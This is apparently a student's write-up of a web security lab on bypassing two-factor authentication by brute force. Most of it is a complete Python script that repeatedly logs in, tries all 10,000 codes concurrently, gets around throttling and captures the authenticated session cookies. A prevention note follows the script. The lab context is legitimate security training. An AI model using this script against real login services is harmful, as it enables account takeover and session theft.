---
topic: Authentication
level: Expert
time_spent: 1.5 hours
date: 14th December, 2026
---
**Vulnerability:**
This lab's two-factor authentication is vulnerable to brute-forcing.

**How I Solved it:**
-  The credentials are given carlos:montoya but the 2FA only lets us attempt 2 times and then we are back on the login page.
-  It does not lock us out so we can keep trying.
-  The main issue is that every time it brings us back on the login page, the code changes which makes it difficult to do a 10000 iterations of brute force but still going through them gives us 63per of chance to get the code and then login in that very session.
- I used the python script for this lab as well and it goes through all the 10000 codes and then logs in as if I try to type the code manually then it wont work.

![](2FA%20bypass%20using%20a%20brute-force%20attack.md_Attachments/Screenshot%20(132).png)

- I was supposed to change the session cookie and then go to my-account to see the account but the lab was solved so I did not go through with the process.

**Payload:**

```
import asyncio
import re
import sys
from urllib.parse import urlparse

import aiohttp

# ---- Config: change LAB to your instance's URL ----------------------------
LAB = "https://0aba007404059054810cbb23005d008f.web-security-academy.net"
USERNAME = "carlos"          # victim creds are given in this lab
PASSWORD = "montoya"
CONCURRENCY = 10             # this lab throttles/locks out under heavy load; keep low.
                             # If you see "never reached 2FA" at the end, drop to 1.
# ---------------------------------------------------------------------------

HOST = urlparse(LAB).hostname

CSRF_RE = re.compile(r'name="csrf"[^>]*value="([^"]+)"')
_done = 0
_reached_2fa = 0             # attempts that actually got to the /login2 step
_errors = 0                  # network/client errors


async def get_csrf(sess, path):
    async with sess.get(LAB + path) as r:
        text = await r.text()
        m = CSRF_RE.search(text)
        return (m.group(1) if m else None), str(r.url)


async def attempt(connector, code, found, result, sem):
    global _done, _reached_2fa, _errors
    if found.is_set():
        return
    async with sem:
        if found.is_set():
            return
        jar = aiohttp.CookieJar()
        async with aiohttp.ClientSession(connector=connector,
                                         connector_owner=False,
                                         cookie_jar=jar) as s:
            try:
                # 1. first factor with the victim's own credentials
                csrf1, _ = await get_csrf(s, "/login")
                async with s.post(LAB + "/login",
                                  data={"csrf": csrf1,
                                        "username": USERNAME,
                                        "password": PASSWORD}) as r:
                    await r.read()

                # 2. land on the 2FA page, refresh csrf
                csrf2, url2 = await get_csrf(s, "/login2")
                if "login2" not in url2:
                    return  # didn't reach the 2FA step (bad creds / lockout / throttle)
                _reached_2fa += 1

                # 3. submit the guess
                async with s.post(LAB + "/login2",
                                  data={"csrf": csrf2, "mfa-code": code},
                                  allow_redirects=False) as r3:
                    loc = r3.headers.get("Location", "")
                    if r3.status in (301, 302) and "my-account" in loc:
                        if not found.is_set():
                            found.set()
                            result["code"] = code
                            target = loc if loc.startswith("http") else LAB + loc
                            async with s.get(target) as racc:
                                body = await racc.text()
                            result["solved"] = ("Log out" in body
                                                or "my-account" in str(racc.url))
                            # keep the authenticated cookies in case you want them
                            result["cookies"] = {c.key: c.value
                                                 for c in jar}
                            print(f"\n[+] Matched code {code} in this session "
                                  f"-> account accessed (lab solved).")
            except aiohttp.ClientError:
                _errors += 1
            finally:
                _done += 1
                if _done % 100 == 0 and not found.is_set():
                    sys.stdout.write(f"\rTried {_done} codes ...")
                    sys.stdout.flush()


async def main():
    connector = aiohttp.TCPConnector(limit=CONCURRENCY, ttl_dns_cache=300)
    found = asyncio.Event()
    result = {}
    sem = asyncio.Semaphore(CONCURRENCY)
    pass_no = 0
    futile = False
    try:
        while not found.is_set():
            pass_no += 1
            reached_before = _reached_2fa
            tasks = [attempt(connector, f"{i:04d}", found, result, sem)
                     for i in range(10000)]
            await asyncio.gather(*tasks)
            if found.is_set():
                break
            if _reached_2fa == reached_before:
                futile = True
                break
            print(f"\n[*] Pass {pass_no} finished with no hit "
                  f"({_done} attempts so far). Re-firing ...")
    finally:
        await connector.close()

    if "code" in result:
        print(f"[+] Done. Logged in as {USERNAME} by matching code "
              f"{result['code']} in a single session.")
        if result.get("solved"):
            print("[+] carlos's account was accessed -> the lab is now SOLVED.")
        else:
            print("[!] Matched, but couldn't confirm /my-account. Re-run if the "
                  "lab banner doesn't flip to solved.")
        print("[i] NOTE: this code is one-time and session-bound. Do NOT type it")
        print("    into the browser login - a fresh login generates a new code.")
        print("    The bypass is what this script just did; the lab is already solved.")
        if result.get("cookies"):
            print(f"[i] Authenticated session cookies (optional, paste into browser "
                  f"DevTools to view the account): {result['cookies']}")
    else:
        print(f"\n[-] Stopped after {pass_no} pass(es), {_done} attempts.")
        print(f"    attempts that reached the 2FA page: {_reached_2fa}/{_done}")
        print(f"    client/network errors:              {_errors}")
        if futile:
            print("    => A whole sweep reached /login2 zero times, so looping")
            print("       can't help - the first factor stopped working.")
        if _reached_2fa == 0:
            print("    => NONE reached /login2. This is NOT a keyspace problem:")
            print("       the first factor never succeeded. Likely causes:")
            print("       - wrong LAB URL, or the lab instance expired")
            print("       - wrong USERNAME/PASSWORD")
            print("       - account locked / throttled: set CONCURRENCY = 1 and retry")
        elif _reached_2fa < _done // 2:
            print("    => Many attempts were throttled/locked out before the 2FA step.")
            print("       Lower CONCURRENCY (try 1-5) and run again.")


if __name__ == "__main__":
    asyncio.run(main())
```

- This code will go through all the iterations as many times it has to until it finds the code and logs in.
**How to prevent it:**
- The flaw is in the attempt/lockout limit which is enforced per session instead of per account, so unlimited re-logins hand out unlimited fresh codes to guess against. Bind the limit to the account and cap issuance.